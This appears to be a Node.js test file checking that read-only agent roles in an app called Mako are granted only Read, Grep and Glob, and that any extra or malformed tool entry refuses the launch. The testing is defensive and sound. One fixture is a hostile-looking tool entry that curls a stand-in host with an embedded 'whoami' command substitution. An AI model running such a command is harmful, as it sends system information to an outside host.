'use strict';
// Run: node app/read-only-roles.test.js
//
// #524: the line main shows when a read-only role's deployed tool list differs from the expected
// one, and a pin on the repo's own role files, so a change to either side changes this test too.

const fs = require('fs');
const path = require('path');
const { READ_ONLY_TOOLS, READ_ONLY_ROLES, REFUSAL_REASON, readOnlyToolsDrift } = require('./read-only-roles');
const { parseRoleFrontmatter } = require('./role-frontmatter');

let passed = 0, failed = 0;
function assert(cond, label) {
  if (cond) { process.stdout.write('  ✓ ' + label + '\n'); passed++; }
  else { process.stderr.write('  x FAIL: ' + label + '\n'); failed++; }
}
function section(t) { process.stdout.write('\n' + t + '\n'); }

const FIX = 'Run scripts/sync-roles.ps1 to redeploy the role files.';

section('the expected lists');
assert(READ_ONLY_TOOLS.join(',') === 'Read,Grep,Glob' && Object.isFrozen(READ_ONLY_TOOLS), 'read-only tools are Read, Grep, Glob (frozen)');
assert(READ_ONLY_ROLES.join(',') === 'reviewer,codebase-scout' && Object.isFrozen(READ_ONLY_ROLES), 'read-only roles are reviewer and codebase-scout (frozen)');
for (const role of READ_ONLY_ROLES) {
  const text = fs.readFileSync(path.join(__dirname, '..', 'agent-roles', role + '.md'), 'utf8');
  const parsed = parseRoleFrontmatter(text);
  assert(parsed.ok && parsed.toolsDeclared && parsed.tools.join(',') === READ_ONLY_TOOLS.join(','),
    `agent-roles/${role}.md grants exactly ${READ_ONLY_TOOLS.join(', ')}`);
  assert(readOnlyToolsDrift(role, parsed.tools) === null, `the repo copy of ${role} gives no line`);
}

section('a matching deployed file');
assert(readOnlyToolsDrift('reviewer', ['Read', 'Grep', 'Glob']) === null, 'the same three tools: no line');
assert(readOnlyToolsDrift('codebase-scout', ['Glob', 'Read', 'Grep']) === null, 'the same three in another order: no line');
assert(readOnlyToolsDrift('reviewer', ['Read', 'Grep', 'Glob', 'Read']) === null, 'a repeated tool: no line');

const REFUSED = (line) => ({ refuse: true, reason: 'role-tools-not-read-only', line });
const same = (got, want) => JSON.stringify(got) === JSON.stringify(want);

section('an extra tool refuses the launch');
assert(REFUSAL_REASON === 'role-tools-not-read-only', 'the refusal reason is a bounded constant');
assert(same(readOnlyToolsDrift('reviewer', ['Read', 'Grep', 'Glob', 'Edit']), REFUSED(
  `role tools differ [reviewer]: the deployed reviewer file grants Edit beyond Read, Grep, Glob; Mako didn't start this read-only pane. ${FIX}`)),
'Edit added: refused, with one line naming it and the fix');
for (const tool of ['Write', 'NotebookEdit', 'Bash', 'WebFetch', 'Task']) {
  assert(readOnlyToolsDrift('codebase-scout', ['Read', 'Grep', 'Glob', tool]).refuse === true, `${tool} added: refused`);
}
assert(same(readOnlyToolsDrift('reviewer', ['Read(/**)', 'Grep', 'Glob']), REFUSED(
  `role tools differ [reviewer]: the deployed reviewer file grants 1 other entry beyond Read, Grep, Glob and lacks Read; Mako didn't start this read-only pane. ${FIX}`)),
'a scoped rule in place of a tool counts as different, refuses, and is not echoed');
{
  const hostile = 'Bash(curl https://example.invalid/$(whoami))';
  const got = readOnlyToolsDrift('codebase-scout', ['Read', 'Grep', 'Glob', hostile, 'x'.repeat(200)]);
  assert(got.refuse === true && got.line.indexOf('example.invalid') === -1 && got.line.indexOf('whoami') === -1
    && got.line.indexOf('xxxx') === -1 && /grants 2 other entries beyond/.test(got.line),
  'tool text that is not a plain name is counted, never echoed');
  const many = Array.from({ length: 12 }, (_, i) => 'Tool' + i);
  const capped = readOnlyToolsDrift('reviewer', ['Read', 'Grep', 'Glob'].concat(many));
  assert(/grants Tool0, Tool1, Tool2, Tool3, Tool4, Tool5, Tool6, Tool7, 4 other entries beyond/.test(capped.line),
    'at most 8 names, then a count');
}

section('a missing tool only reports');
assert(same(readOnlyToolsDrift('codebase-scout', ['Read', 'Glob']), { refuse: false,
  line: `role tools differ [codebase-scout]: the deployed codebase-scout file lacks Grep; the pane started. ${FIX}` }),
'Grep missing: the pane starts, and the line names it');
assert(same(readOnlyToolsDrift('reviewer', ['Read', 'Bash']), REFUSED(
  `role tools differ [reviewer]: the deployed reviewer file grants Bash beyond Read, Grep, Glob and lacks Grep, Glob; Mako didn't start this read-only pane. ${FIX}`)),
'an extra and missing tools together: refused, one line names both');

section('a tool list that is not a list refuses (defensive)');
for (const tools of [undefined, null, 'Read, Grep, Glob']) {
  assert(same(readOnlyToolsDrift('reviewer', tools), REFUSED(
    `role tools differ [reviewer]: Mako couldn't read the deployed reviewer file's tools, so it didn't start the pane. ${FIX}`)),
  `tools ${JSON.stringify(tools)}: refused, and the line says so`);
}

section('other roles');
for (const role of ['builder', 'web-scout', 'operator', 'page-reader', 'Reviewer', '', undefined]) {
  assert(readOnlyToolsDrift(role, ['Read', 'Edit', 'Bash']) === null, `${JSON.stringify(role)}: no line`);
}

section('the same roles everywhere: the renderer\'s readOnly flags and main\'s role sets');
{
  const app = fs.readFileSync(path.join(__dirname, 'renderer', 'app.js'), 'utf8');
  const table = app.slice(app.indexOf('const ROLES = {'), app.indexOf('\n};', app.indexOf('const ROLES = {')));
  const rendererReadOnly = [];
  for (const m of table.matchAll(/^\s*'?([a-z-]+)'?:\s*\{[^\n]*\breadOnly:\s*true\b/gm)) rendererReadOnly.push(m[1]);
  assert(table.length > 0 && rendererReadOnly.length >= 2, `fixture: the renderer's ROLES table lists read-only roles (${rendererReadOnly.join(', ')})`);
  assert(rendererReadOnly.slice().sort().join(',') === READ_ONLY_ROLES.slice().sort().join(','),
    'the roles the renderer marks readOnly are exactly the ones main checks');
  const main = fs.readFileSync(path.join(__dirname, 'main.js'), 'utf8');
  const setOf = (name) => {
    const m = main.match(new RegExp('^const ' + name + ' = new Set\\(\\[([^\\]]*)\\]\\);', 'm'));
    return m ? m[1].split(',').map((x) => x.trim().replace(/^'|'$/g, '')).filter(Boolean) : [];
  };
  const valid = setOf('VALID_ROLES');
  const fenced = setOf('FENCED_ROLES');
  assert(valid.length > 0 && fenced.length > 0, 'fixture: main.js lists VALID_ROLES and FENCED_ROLES');
  assert(READ_ONLY_ROLES.every((r) => valid.includes(r) && !fenced.includes(r)), 'every read-only role is a valid, unfenced role in main');
  const roleFiles = fs.readdirSync(path.join(__dirname, '..', 'agent-roles')).filter((f) => f.endsWith('.md'));
  const exactlyReadOnly = roleFiles.filter((f) => {
    const parsed = parseRoleFrontmatter(fs.readFileSync(path.join(__dirname, '..', 'agent-roles', f), 'utf8'));
    return parsed.ok && parsed.tools.slice().sort().join(',') === READ_ONLY_TOOLS.slice().sort().join(',');
  }).map((f) => f.slice(0, -3));
  assert(exactlyReadOnly.slice().sort().join(',') === READ_ONLY_ROLES.slice().sort().join(','),
    'every agent-roles file granting exactly Read, Grep, Glob is a read-only role here, and no other');
}

section('main wires it into the pty-start authority');
{
  const src = fs.readFileSync(path.join(__dirname, 'main.js'), 'utf8');
  const start = src.indexOf('const ptyStartAuthority = createPtyStartAuthority({');
  const end = src.indexOf('logRefusal:', start);
  const construction = start === -1 ? '' : src.slice(start, end);
  assert(construction.indexOf('checkRoleTools: (role, tools) => readOnlyToolsDrift(role, tools),') !== -1,
    'the authority gets readOnlyToolsDrift as checkRoleTools');
  assert(/const \{ readOnlyToolsDrift \} = require\('\.\/read-only-roles'\);/.test(src), 'main requires the module');
}

process.stdout.write(`\nread-only-roles: ${passed} passed, ${failed} failed\n`);
process.exitCode = failed ? 1 : 0;
